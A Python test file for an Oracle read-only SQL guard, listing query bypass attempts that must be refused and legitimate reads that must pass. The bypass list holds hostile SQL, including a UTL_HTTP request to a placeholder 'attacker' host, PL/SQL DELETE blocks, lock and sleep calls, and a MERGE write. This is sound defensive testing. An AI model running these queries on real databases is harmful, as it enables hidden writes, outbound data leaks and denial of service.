"""Oracle read-only guard: shared bypass corpus plus Oracle-specific cases.

Symptom that motivated this: the keyword guard let structurally-hidden
writes through (data-modifying CTEs, ``SELECT ... INTO``, ``EXPLAIN
ANALYZE <write>``, ``CALL`` / procedure blocks, a second statement after
``;``) and every side-effecting function call that is spelled as a
``SELECT``. Each attack below must be refused; each read must still run.
"""

from __future__ import annotations

import logging

import pytest
from datalic_db_core.read_only import ReadOnlyViolationError
from datalic_db_core.read_guard import ReadOnlyQueryError
from datalic_db_core.read_guard_corpus import BYPASS_ATTEMPTS, LEGITIMATE_READS

from datalic_oracle.read_guard import enforce_oracle_read_only, raise_if_not_read_only

DIALECT_BYPASSES = [
    'BEGIN DELETE FROM t; END;',
    'DECLARE x NUMBER; BEGIN NULL; END;',
    "EXEC dbms_stats.gather_table_stats('A', 'T')",
    'CALL p()',
    "SELECT DBMS_PIPE.RECEIVE_MESSAGE('x', 10) FROM dual",
    "SELECT UTL_HTTP.REQUEST('http://attacker') FROM dual",
    'SELECT SYS.DBMS_LOCK.SLEEP(10) FROM dual',
    "SELECT dbms_xmlgen.getxml('DELETE FROM t') FROM dual",
    'SELECT * FROM t FOR UPDATE NOWAIT',
    'LOCK TABLE t IN EXCLUSIVE MODE',
    'ALTER SESSION SET CURRENT_SCHEMA = x',
    'MERGE INTO t USING s ON (t.id = s.id) WHEN MATCHED THEN UPDATE SET t.a = s.a',
]

DIALECT_READS = [
    'SELECT * FROM t FETCH FIRST 10 ROWS ONLY',
    "SELECT a, LISTAGG(b, ',') WITHIN GROUP (ORDER BY b) FROM t GROUP BY a",
    "SELECT NVL(a, 0), DECODE(b, 1, 'one', 'other') FROM t",
    'SELECT * FROM t WHERE ROWNUM <= 10',
    'SELECT SYSDATE FROM dual',
]

# Portable reads whose ANSI spelling this dialect does not accept.
_NOT_THIS_DIALECT: set[str] = set()


@pytest.fixture(autouse=True)
def _quiet(caplog):
    caplog.set_level(logging.ERROR)


@pytest.mark.parametrize("sql", [*BYPASS_ATTEMPTS, *DIALECT_BYPASSES])
def test_bypass_is_refused(sql):
    with pytest.raises(ReadOnlyQueryError):
        enforce_oracle_read_only(sql)


@pytest.mark.parametrize("sql", DIALECT_BYPASSES)
def test_bypass_is_refused_with_the_canonical_read_only_error(sql):
    with pytest.raises(ReadOnlyViolationError):
        raise_if_not_read_only(sql)


@pytest.mark.parametrize("sql", [*LEGITIMATE_READS, *DIALECT_READS])
def test_legitimate_read_is_accepted(sql):
    if sql in _NOT_THIS_DIALECT:
        pytest.skip("not valid syntax in this dialect")
    enforce_oracle_read_only(sql)
    raise_if_not_read_only(sql)
